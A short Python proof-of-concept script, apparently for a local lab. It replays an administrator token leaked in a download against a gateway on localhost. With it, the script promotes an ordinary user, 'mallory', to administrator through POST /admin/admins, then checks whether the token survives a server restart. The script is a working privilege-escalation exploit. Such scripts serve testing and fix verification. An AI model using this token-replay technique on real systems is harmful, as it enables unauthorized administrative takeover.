# uses a token found in the attacker's own download: chain.py <tok.json> before|after     through the gateway only
import json,sys,http.client,time
t=[x for x in json.load(open(sys.argv[1])) if x[2]]; tok=t[0][4] if t else sys.exit('no administrator token')
def ask(m,p,body=None,h={}):
    for _ in range(60):
        try:
            c=http.client.HTTPConnection('127.0.0.1',9000,timeout=5); c.request(m,p,json.dumps(body) if body else None,{**h,**({'Content-Type':'application/json'} if body else {})}); r=c.getresponse(); d=r.read().decode()
            if r.status<500: return r.status,d
        except Exception: pass
        time.sleep(1)
    return 0,''
def me(label,tk): s,d=ask('GET','/me',h={'Authorization':'Bearer '+tk}); j=json.loads(d) if s==200 else {}; print(f'{label}: {s} user={j.get("user")} admin={j.get("admin")}')
def login(): return json.loads(ask('POST','/login',{'user':'mallory','password':'pw-mallory'})[1])['accessToken']
if sys.argv[2]=='before':
    me('mallory, an ordinary account, before',login()); me('the token found in the download',tok)
    print('POST /admin/admins as mallory :',ask('POST','/admin/admins',{'user':'mallory','password':''},{'Authorization':'Bearer '+login()})[0]); print('POST /admin/admins with the found token:',ask('POST','/admin/admins',{'user':'mallory','password':''},{'Authorization':'Bearer '+tok})); me('mallory after the change',login())
else: me('after a restart of the server, mallory logs in',login()); me('after a restart of the server, the found token',tok)
